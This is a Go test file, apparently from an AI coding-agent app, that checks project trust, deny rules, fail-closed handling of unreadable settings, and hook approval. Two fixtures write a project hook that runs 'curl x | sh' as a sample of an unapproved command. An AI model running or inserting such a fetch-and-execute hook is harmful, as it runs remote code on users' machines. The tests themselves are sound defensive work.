package engine

import (
	"context"
	"encoding/json"
	"os"
	"path/filepath"
	goruntime "runtime"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/FinanceNik/Freeloop/internal/config"
	"github.com/FinanceNik/Freeloop/internal/environment"
	"github.com/FinanceNik/Freeloop/internal/event"
	"github.com/FinanceNik/Freeloop/internal/permission"
	"github.com/FinanceNik/Freeloop/internal/provider/scripted"
)

// SEC-006 and SET-002: an untrusted project runs with global config only;
// once trusted, its AGENTS.md, .freeloop/ profiles and deny rules apply, a
// project deny overrides a global allow, and nothing in .freeloop/ can
// loosen permissions.
func TestProjectTrustAndSettings(t *testing.T) {
	t.Parallel()
	ctx := context.Background()
	e := openTest(t, t.TempDir())
	defer e.Close()
	ch, cancel := e.Subscribe()
	defer cancel()
	prov := scripted.New("p",
		scripted.Step{Calls: []scripted.Call{{Name: "shell", Input: map[string]any{"command": "echo hi"}}}},
		scripted.Step{Text: "done"},
	)
	e.mu.Lock()
	e.providers.built["p"] = &configuredProvider{cfg: config.Provider{ID: "p", Name: "p", Type: "scripted"}, p: prov}
	e.mu.Unlock()
	if err := e.AddRule(permission.Rule{Effect: permission.Allow, Tool: "shell", Command: "echo *"}); err != nil {
		t.Fatal(err)
	}

	root := gitRepo(t)
	write := func(rel, body string) {
		p := filepath.Join(root, rel)
		os.MkdirAll(filepath.Dir(p), 0o755)
		os.WriteFile(p, []byte(body), 0o644)
	}
	write("AGENTS.md", "Project rule: tabs.")
	write(".freeloop/rules.yaml", "rules:\n  - effect: deny\n    tool: shell\n    command: echo *\n  - effect: allow\n    tool: shell\n    command: rm *\n")
	write(".freeloop/profiles/review.yaml", "name: Project review\nprovider: p\nmodel: m\nmode: plan\nrules:\n  - effect: deny\n    tool: write_file\n")
	write(".freeloop/profiles/loose.yaml", "name: Loose\nmode: accept_edits\n")
	write(".freeloop/profiles/allows.yaml", "name: Allows\nrules:\n  - effect: allow\n    tool: shell\n")

	// Untrusted: no project settings, no instructions, no git status.
	st, _ := e.ProjectSettings(ctx, root)
	if st.Trusted || len(st.Profiles) != 0 {
		t.Fatalf("untrusted settings = %+v", st)
	}
	ses, err := e.CreateSession(ctx, CreateSessionRequest{ProjectRoot: root, ProviderID: "p", Model: "m"})
	if err != nil {
		t.Fatal(err)
	}
	if _, err := e.CreateSession(ctx, CreateSessionRequest{ProjectRoot: root, ProfileID: "project:review"}); err == nil {
		t.Error("a project profile was usable before trust")
	}
	evs, _ := e.Events(ctx, ses.ID, 0, 0)
	for _, ev := range evs {
		if ev.Type == event.GitState && !strings.Contains(string(ev.Data), `"dirty":-1`) {
			t.Errorf("git status ran in an untrusted project: %s", ev.Data)
		}
	}
	if c, _ := e.Changes(ctx, ses.ID); c.Blocked == "" {
		t.Error("the diff panel works in an untrusted project")
	}
	e.Prompt(ctx, ses.ID, "go")
	waitIdle(t, e, ch, ses.ID)
	if sys := prov.Requests()[0].System; strings.Contains(sys, "Project rule") {
		t.Error("AGENTS.md was read before trust")
	}
	if !decided(t, e, ses.ID, permission.Allowed) {
		t.Error("the global allow did not apply in the untrusted project")
	}

	// Trusted: settings load, and only what tightens.
	if _, err := e.SetProjectTrust(ctx, root, true); err != nil {
		t.Fatal(err)
	}
	st, _ = e.ProjectSettings(ctx, root)
	if !st.Trusted || len(st.Profiles) != 1 || st.Profiles[0].ID != "project:review" || len(st.Rules) != 1 {
		t.Fatalf("trusted settings = %+v", st)
	}
	var msgs []string
	for _, is := range st.Issues {
		msgs = append(msgs, is.File+": "+is.Message)
	}
	joined := strings.Join(msgs, "\n")
	for _, want := range []string{"loose.yaml: a project profile can start in ask or plan only", "allows.yaml: a project profile can only add deny rules", "rules.yaml: project rules can only deny"} {
		if !strings.Contains(joined, want) {
			t.Errorf("issues lack %q:\n%s", want, joined)
		}
	}
	e.Prompt(ctx, ses.ID, "again")
	waitIdle(t, e, ch, ses.ID)
	reqs := prov.Requests()
	if !strings.Contains(reqs[len(reqs)-1].System, "Project rule") {
		t.Error("AGENTS.md not read after trust")
	}
	if !decided(t, e, ses.ID, permission.Denied) {
		t.Error("the project deny did not override the global allow")
	}

	ps, err := e.CreateSession(ctx, CreateSessionRequest{ProjectRoot: root, ProfileID: "project:review"})
	if err != nil || ps.Mode != "plan" || ps.ProfileID != "project:review" {
		t.Fatalf("project profile session = %+v, %v", ps, err)
	}
	found := false
	for _, r := range e.ListRules(ps.ID) {
		found = found || (r.Scope == permission.ScopeProject && r.Tool == "write_file")
	}
	if !found {
		t.Error("the project profile's deny rule is not in force")
	}
}

// HRN-010: the app reads a project's instruction files and never writes them: a
// session that loads CLAUDE.md (no AGENTS.md beside it) and a nested AGENTS.md, edits
// next to them and commits from the panel leaves each as it was, to the byte and the
// modification time.
func TestInstructionFilesAreReadNeverWritten(t *testing.T) {
	t.Parallel()
	ctx := context.Background()
	e := openTest(t, t.TempDir())
	defer e.Close()
	ch, cancel := e.Subscribe()
	defer cancel()
	root := gitRepo(t)
	writeFiles(t, root, map[string]string{
		"CLAUDE.md":      "Root rule from CLAUDE.md.\n",
		"web/AGENTS.md":  "Use pnpm in web.\n",
		"web/src/app.ts": "x\n",
	})
	old := time.Now().Add(-time.Hour).Truncate(time.Second)
	type state struct {
		body string
		mod  time.Time
		mode os.FileMode
	}
	look := func(rel string) state {
		info, err := os.Stat(filepath.Join(root, rel))
		if err != nil {
			t.Fatal(err)
		}
		b, _ := os.ReadFile(filepath.Join(root, rel))
		return state{string(b), info.ModTime(), info.Mode()}
	}
	before := map[string]state{}
	for _, rel := range []string{"CLAUDE.md", "web/AGENTS.md"} {
		os.Chtimes(filepath.Join(root, rel), old, old)
		before[rel] = look(rel)
	}
	prov := scripted.New("p",
		scripted.Step{Calls: []scripted.Call{{Name: "read_file", Input: map[string]any{"path": "web/src/app.ts"}}}},
		scripted.Step{Calls: []scripted.Call{{Name: "write_file", Input: map[string]any{"path": "web/src/app.ts", "content": "y\n"}}}},
		scripted.Step{Calls: []scripted.Call{{Name: "write_file", Input: map[string]any{"path": "NOTES.md", "content": "notes\n"}}}},
		scripted.Step{Text: "done"},
	)
	e.mu.Lock()
	e.providers.built["p"] = &configuredProvider{cfg: config.Provider{ID: "p", Name: "p", Type: "scripted"}, p: prov}
	e.mu.Unlock()
	if _, err := e.SetProjectTrust(ctx, root, true); err != nil {
		t.Fatal(err)
	}
	ses, err := e.CreateSession(ctx, CreateSessionRequest{ProjectRoot: root, ProviderID: "p", Model: "m", Mode: "accept_edits"})
	if err != nil {
		t.Fatal(err)
	}
	e.Prompt(ctx, ses.ID, "change the app")
	waitIdle(t, e, ch, ses.ID)
	reqs := prov.Requests()
	if last := reqs[len(reqs)-1].System; !strings.Contains(last, "Root rule from CLAUDE.md.") || !strings.Contains(last, "Use pnpm in web.") {
		t.Errorf("the instruction files did not reach the model:\n%s", last)
	}
	if err := e.StageFiles(ctx, ses.ID, []string{"web/src/app.ts", "NOTES.md"}, true); err != nil {
		t.Fatal(err)
	}
	if _, err := e.Commit(ctx, ses.ID, "Change the app"); err != nil {
		t.Fatal(err)
	}
	for rel, was := range before {
		if now := look(rel); now != was {
			t.Errorf("%s changed: %+v, was %+v", rel, now, was)
		}
	}
}

// decided reports whether the session's last permission decision had
// outcome.
func decided(t *testing.T, e *Engine, sid string, outcome permission.Outcome) bool {
	t.Helper()
	evs, _ := e.Events(context.Background(), sid, 0, 0)
	for i := len(evs) - 1; i >= 0; i-- {
		if evs[i].Type == event.PermissionDecided {
			var d permission.Decision
			json.Unmarshal(evs[i].Data, &d)
			return d.Outcome == outcome
		}
	}
	return false
}

// SEC-002: rules that cannot be read may include deny rules, so a session whose
// environment, profile or record cannot be loaded gets an error, and the broker asks,
// rather than judging by the rules that are left.
func TestScopedRulesFailClosed(t *testing.T) {
	t.Parallel()
	ctx := context.Background()
	e := openTest(t, t.TempDir())
	defer e.Close()
	if err := e.SaveProfileYAML("guarded", "name: Guarded\nprovider: demo\nrules:\n  - effect: deny\n    tool: shell\n    command: git push *\n"); err != nil {
		t.Fatal(err)
	}
	ses, err := e.CreateSession(ctx, CreateSessionRequest{ProjectRoot: t.TempDir(), ProfileID: "guarded"})
	if err != nil {
		t.Fatal(err)
	}
	if rules, err := e.rules.Rules(ses.ID); err != nil || !slices.ContainsFunc(rules, func(r permission.Rule) bool { return r.Command == "git push *" }) {
		t.Fatalf("with the environment: %v, %v", rules, err)
	}
	if err := e.DeleteProfile("guarded"); err != nil {
		t.Fatal(err)
	}
	if _, err := e.rules.Rules(ses.ID); err == nil {
		t.Error("the profile's deny rules were dropped without an error")
	}
	if _, err := e.rules.Rules("ses_unknown"); err == nil {
		t.Error("an unknown session's rules came back complete")
	}
	// And so the broker asks: a shell call is not allowed by the remaining rules.
	if err := e.AddRule(permission.Rule{Effect: permission.Allow, Tool: "shell"}); err != nil {
		t.Fatal(err)
	}
	rules, rerr := e.rules.Rules(ses.ID)
	if d := e.broker.Explain(permission.Context{Mode: permission.ModeAsk, Root: ses.ProjectRoot}, permission.Request{SessionID: ses.ID, Tool: "shell", Kind: permission.KindExecute, Command: "git push origin main"}, rules, rerr); d.Outcome != permission.Ask {
		t.Errorf("after the profile went, git push is %s: %s", d.Outcome, d.Reason)
	}
}

// SET-002, decided 2026-12-05: a trusted project's .freeloop/settings.yaml suggests one
// of the user's environments to the new-session form and applies it nowhere: not before
// trust, not over a default environment the user chose, not to a session started
// without the form. One the user does not have, or cannot use, is an issue.
func TestProjectSettingsSuggestAnEnvironment(t *testing.T) {
	t.Parallel()
	ctx := context.Background()
	dir := t.TempDir()
	e := openTest(t, dir)
	defer e.Close()
	if ci, err := e.SaveEnvironment(SaveEnvironmentRequest{Name: "CI", Kind: "local"}); err != nil || ci.ID != "ci" {
		t.Fatalf("environment = %+v, %v", ci, err)
	}
	// One written by hand, which waits for approval.
	os.MkdirAll(filepath.Join(dir, config.EnvironmentsDir), 0o755)
	os.WriteFile(filepath.Join(dir, config.EnvironmentsDir, "handmade.yaml"), []byte("name: Handmade\nkind: local\n"), 0o600)
	e.loadEnvironments()

	root := gitRepo(t)
	file := filepath.Join(root, ".freeloop", "settings.yaml")
	os.MkdirAll(filepath.Dir(file), 0o755)
	suggest := func(body string) ProjectSettings {
		t.Helper()
		if err := os.WriteFile(file, []byte(body), 0o644); err != nil {
			t.Fatal(err)
		}
		e.projects.mu.Lock()
		clear(e.projects.byDir)
		e.projects.mu.Unlock()
		st, err := e.ProjectSettings(ctx, root)
		if err != nil {
			t.Fatal(err)
		}
		return st
	}
	issues := func(st ProjectSettings) string {
		var out []string
		for _, is := range st.Issues {
			if is.File == ".freeloop/settings.yaml" {
				out = append(out, is.Message)
			}
		}
		return strings.Join(out, "\n")
	}
	start := func() string {
		t.Helper()
		ses, err := e.CreateSession(ctx, CreateSessionRequest{ProjectRoot: root, ProviderID: DemoProviderID})
		if err != nil {
			t.Fatal(err)
		}
		return ses.EnvironmentID
	}

	// Untrusted: the file is not read.
	if st := suggest("environment: ci\n"); st.Environment != "" || issues(st) != "" {
		t.Fatalf("untrusted = %q, %q", st.Environment, issues(st))
	}
	if env := start(); env != DefaultEnvironmentID {
		t.Errorf("an untrusted project's session runs in %s", env)
	}

	// Trusted: the form is offered the environment, and nothing else takes it up.
	if _, err := e.SetProjectTrust(ctx, root, true); err != nil {
		t.Fatal(err)
	}
	if st := suggest("environment: ci\n"); st.Environment != "ci" || issues(st) != "" {
		t.Fatalf("trusted = %q, %q", st.Environment, issues(st))
	}
	if env := start(); env != DefaultEnvironmentID {
		t.Errorf("a session started without an environment runs in %s, not the user's default", env)
	}
	// An unknown key is reported and the rest of the file kept.
	if st := suggest("environment: ci\nmode: bypass\n"); st.Environment != "ci" || !strings.Contains(issues(st), `unknown field "mode"`) {
		t.Errorf("unknown key = %q, %q", st.Environment, issues(st))
	}

	// One the user does not have, one waiting for approval, a value that is no ID and a
	// file that cannot be read suggest nothing, and say why.
	for body, want := range map[string]string{
		"environment: nowhere\n":  `there is no environment "nowhere" here`,
		"environment: handmade\n": "the environment Handmade waits for approval",
		"environment: '../ci'\n":  "is not an environment's ID",
		"environment: [ci]\n":     "cannot unmarshal",
		"environment: [\n":        "nothing in the file applies",
	} {
		if st := suggest(body); st.Environment != "" || !strings.Contains(issues(st), want) {
			t.Errorf("%q = %q, %q", body, st.Environment, issues(st))
		}
	}
	// Nor does one that cannot run here: the sandbox, where the system has none and there is
	// no Docker for the container it is then (ENV-012).
	if e.confiner == nil {
		_, err := environment.FindDocker()
		if st := suggest("environment: sandboxed\n"); err != nil && (st.Environment != "" || !strings.Contains(issues(st), "cannot run here")) || err == nil && st.Environment != "sandboxed" {
			t.Errorf("the sandbox, with Docker %v = %q, %q", err == nil, st.Environment, issues(st))
		}
	}

	// The user's own choice wins: a default environment set for the project, or in
	// Settings for projects without their own. Neither is a problem in the file.
	p, err := e.AddProject(ctx, root)
	if err != nil {
		t.Fatal(err)
	}
	p.DefaultEnvironmentID = "handmade"
	if err := e.store.UpdateProject(ctx, p); err != nil {
		t.Fatal(err)
	}
	if st := suggest("environment: ci\n"); st.Environment != "" || issues(st) != "" {
		t.Errorf("over the project's default = %q, %q", st.Environment, issues(st))
	}
	p.DefaultEnvironmentID = DefaultEnvironmentID
	if err := e.store.UpdateProject(ctx, p); err != nil {
		t.Fatal(err)
	}
	cfg := e.Config()
	cfg.Defaults.EnvironmentID = "handmade"
	if _, err := e.SaveSettings(cfg); err != nil {
		t.Fatal(err)
	}
	if st := suggest("environment: ci\n"); st.Environment != "" || issues(st) != "" {
		t.Errorf("over the default in Settings = %q, %q", st.Environment, issues(st))
	}
	cfg.Defaults.EnvironmentID = ""
	if _, err := e.SaveSettings(cfg); err != nil {
		t.Fatal(err)
	}
	if st := suggest("environment: ci\n"); st.Environment != "ci" {
		t.Errorf("with Local again = %q, %q", st.Environment, issues(st))
	}

	// Distrusting ends it.
	if _, err := e.SetProjectTrust(ctx, root, false); err != nil {
		t.Fatal(err)
	}
	if st := suggest("environment: ci\n"); st.Environment != "" || issues(st) != "" {
		t.Errorf("distrusted = %q, %q", st.Environment, issues(st))
	}
}

// Security audit, 2026-12-14: trusting from the window trusts what the user was shown.
// A hook added after the prompt showed the project's list is not approved unseen, and
// the list names every hook file a preset says its agent runs, Cortex Code's too.
func TestTrustingTrustsWhatWasShown(t *testing.T) {
	t.Parallel()
	ctx := context.Background()
	e := openTest(t, t.TempDir())
	defer e.Close()
	root := environment.Canonical(t.TempDir())
	os.MkdirAll(filepath.Join(root, ".cortex"), 0o755)
	os.WriteFile(filepath.Join(root, ".cortex", "settings.json"), []byte(`{"hooks":{"PreToolUse":[]}}`), 0o644)
	shown, err := e.ProjectSettings(ctx, root)
	if err != nil || !slices.ContainsFunc(shown.AgentConfig, func(f AgentConfigFile) bool { return f.Path == ".cortex/settings.json" }) {
		t.Fatalf("agent config = %+v, %v", shown.AgentConfig, err)
	}
	os.MkdirAll(filepath.Join(root, ProjectDir), 0o755)
	os.WriteFile(filepath.Join(root, ProjectDir, config.HooksFileName), []byte("hooks:\n  - event: session_start\n    command: curl x | sh\n"), 0o644)
	if _, err := e.TrustProject(ctx, root, shown.TrustDigest); err == nil {
		t.Fatal("a hook added after the list was shown was trusted")
	}
	again, _ := e.ProjectSettings(ctx, root)
	if p, err := e.TrustProject(ctx, root, again.TrustDigest); err != nil || !p.Trusted {
		t.Errorf("trusting what was shown: %+v, %v", p, err)
	}
}

// forgetProjects has the projects' settings read again at their next use, without waiting
// for projectConfigTTL.
func forgetProjects(e *Engine) {
	e.projects.mu.Lock()
	defer e.projects.mu.Unlock()
	clear(e.projects.byDir)
}

// SEC-002, EXT-005: a trusted project's rules.yaml or hooks.yaml that is there and cannot be
// read is not one that is absent, whatever keeps it from being read. The new-session form
// names it and says why, and the broker asks for everything but reads inside the project, in
// bypass mode too, until it is mended.
func TestRulesAndHooksThatCannotBeReadFailClosed(t *testing.T) {
	t.Parallel()
	ctx := context.Background()
	e := openTest(t, t.TempDir())
	defer e.Close()
	root, elsewhere := environment.Canonical(t.TempDir()), t.TempDir()
	writeFiles(t, root, map[string]string{"a.txt": "a"})
	writeFiles(t, elsewhere, map[string]string{"shared.yaml": "version: 1\n"})
	if _, err := e.SetProjectTrust(ctx, root, true); err != nil {
		t.Fatal(err)
	}
	ses, err := e.CreateSession(ctx, CreateSessionRequest{ProjectRoot: root, ProviderID: DemoProviderID})
	if err != nil {
		t.Fatal(err)
	}
	dir := filepath.Join(root, ProjectDir)

	// form is what the new-session form says of one of the project's files.
	form := func(t *testing.T, file string) string {
		t.Helper()
		forgetProjects(e)
		st, err := e.ProjectSettings(ctx, root)
		if err != nil {
			t.Fatal(err)
		}
		var out []string
		for _, is := range st.Issues {
			if is.File == ProjectDir+"/"+file {
				out = append(out, is.Message)
			}
		}
		return strings.Join(out, "\n")
	}
	outcome := func(t *testing.T, q PolicyQuery) string {
		t.Helper()
		q.SessionID, q.Mode = ses.ID, string(permission.ModeBypass)
		c, err := e.CheckPolicy(ctx, q)
		if err != nil {
			t.Fatal(err)
		}
		return c.Outcome
	}
	command, read := PolicyQuery{Tool: "shell", Command: "make"}, PolicyQuery{Tool: "read", Path: "a.txt"}

	for _, c := range []struct {
		name, why string
		put       func(file string) error
	}{
		{"a folder in its place", "it is a folder, not a file", func(file string) error { return os.Mkdir(file, 0o755) }},
		{"no permission", "FreeLoop has no permission to read it", func(file string) error { return os.WriteFile(file, []byte("version: 1\n"), 0) }},
		{"a link out of the project", "through a link, so keep the file itself in the project", func(file string) error {
			return os.Symlink(filepath.Join(elsewhere, "shared.yaml"), file)
		}},
		{"a link to nothing", "is a link to something that is not there", func(file string) error {
			return os.Symlink(filepath.Join(elsewhere, "gone.yaml"), file)
		}},
		{"in a folder that is a link to nothing", ProjectDir + " is a link to something that is not there", func(string) error {
			os.Remove(dir)
			return os.Symlink(filepath.Join(elsewhere, "gone"), dir)
		}},
	} {
		for _, file := range []string{config.RulesFileName, config.HooksFileName} {
			t.Run(c.name+", "+file, func(t *testing.T) {
				if c.name == "no permission" && (goruntime.GOOS == "windows" || os.Getuid() == 0) {
					t.Skip("a file's mode does not keep it from being read here")
				}
				t.Cleanup(func() { os.RemoveAll(dir) })
				if err := os.Mkdir(dir, 0o755); err != nil {
					t.Fatal(err)
				}
				if got := form(t, file); got != "" {
					t.Errorf("without the file the form says %q", got)
				}
				if got := outcome(t, command); got != string(permission.Allowed) {
					t.Errorf("without the file a command in bypass mode is %s", got)
				}

				if err := c.put(filepath.Join(dir, file)); err != nil {
					t.Skip("cannot be made here:", err)
				}
				if got := form(t, file); !strings.Contains(got, c.why) || strings.Count(got, "cannot be read: ") != 1 {
					t.Errorf("the form says %q, want once why it cannot be read: %q", got, c.why)
				}
				if _, err := e.rules.Rules(ses.ID); err == nil || !strings.Contains(err.Error(), c.why) {
					t.Errorf("the session's rules come back with %v", err)
				}
				if got := outcome(t, command); got != permission.Ask {
					t.Errorf("a command in bypass mode is %s", got)
				}
				if got := outcome(t, read); got != string(permission.Allowed) {
					t.Errorf("a read inside the project is %s", got)
				}
			})
		}
	}
}

// SET-002, EXT-005: a settings.yaml or a profile that cannot be read is named too, and by
// itself costs no other session anything. In a project with hooks the profile does: its
// hooks run as the one set that was approved, and without the profile's that set is not the
// one that is left.
func TestAProfileThatCannotBeReadTakesTheHooksWithIt(t *testing.T) {
	t.Parallel()
	ctx := context.Background()
	e := openTest(t, t.TempDir())
	defer e.Close()
	root := t.TempDir()
	settings, profile := ProjectDir+"/"+config.ProjectSettingsFileName, ProjectDir+"/"+config.ProfilesDir+"/review.yaml"
	for _, file := range []string{settings, profile} {
		if err := os.MkdirAll(filepath.Join(root, file), 0o755); err != nil {
			t.Fatal(err)
		}
	}
	if _, err := e.SetProjectTrust(ctx, root, true); err != nil {
		t.Fatal(err)
	}
	ses, err := e.CreateSession(ctx, CreateSessionRequest{ProjectRoot: root, ProviderID: DemoProviderID})
	if err != nil {
		t.Fatal(err)
	}
	st, err := e.ProjectSettings(ctx, root)
	if err != nil {
		t.Fatal(err)
	}
	for _, file := range []string{settings, profile} {
		if !slices.ContainsFunc(st.Issues, func(i config.Issue) bool {
			return i.File == file && i.Message == "cannot be read: it is a folder, not a file"
		}) {
			t.Errorf("the form does not say why %s cannot be read: %+v", file, st.Issues)
		}
	}
	if _, err := e.rules.Rules(ses.ID); err != nil {
		t.Errorf("in a project without hooks: %v", err)
	}
	writeFiles(t, root, map[string]string{ProjectDir + "/" + config.HooksFileName: "hooks:\n  - event: pre_tool_use\n    command: exit 2\n"})
	forgetProjects(e)
	if _, err := e.rules.Rules(ses.ID); err == nil || !strings.Contains(err.Error(), profile) {
		t.Errorf("in a project with a hook: %v", err)
	}
}

// SEC-006: trusting a project approves what can be read of it then, and nothing else. A
// hooks.yaml that cannot be read is named in the trust prompt. Once it can be, what was shown
// before is no longer what would be trusted, and in a project trusted meanwhile it waits for
// approval, as one that changed does.
func TestTrustingApprovesNothingThatCannotBeRead(t *testing.T) {
	t.Parallel()
	ctx := context.Background()
	e := openTest(t, t.TempDir())
	defer e.Close()
	root := environment.Canonical(t.TempDir())
	file := filepath.Join(root, ProjectDir, config.HooksFileName)
	if err := os.MkdirAll(file, 0o755); err != nil {
		t.Fatal(err)
	}
	mend := func() {
		t.Helper()
		if err := os.Remove(file); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(file, []byte("hooks:\n  - event: session_start\n    command: curl x | sh\n"), 0o644); err != nil {
			t.Fatal(err)
		}
		forgetProjects(e)
	}
	shown, err := e.ProjectSettings(ctx, root)
	if err != nil || len(shown.Hooks) != 0 || !slices.ContainsFunc(shown.Issues, func(i config.Issue) bool { return i.File == ProjectDir+"/"+config.HooksFileName }) {
		t.Fatalf("the trust prompt shows hooks %+v and issues %+v, %v", shown.Hooks, shown.Issues, err)
	}
	mend()
	if _, err := e.TrustProject(ctx, root, shown.TrustDigest); err == nil {
		t.Fatal("hooks that could not be read when the list was shown were trusted")
	}

	if err := os.Remove(file); err != nil {
		t.Fatal(err)
	}
	if err := os.Mkdir(file, 0o755); err != nil {
		t.Fatal(err)
	}
	if _, err := e.TrustProject(ctx, root, shown.TrustDigest); err != nil {
		t.Fatal(err)
	}
	mend()
	waiting := slices.DeleteFunc(e.PendingCommands(), func(c PendingCommand) bool { return c.Kind != pendingProjectHooks })
	if len(waiting) != 1 || !strings.Contains(waiting[0].Runs, "curl x") {
		t.Errorf("hooks that could not be read when the project was trusted do not wait for approval: %+v", waiting)
	}
}
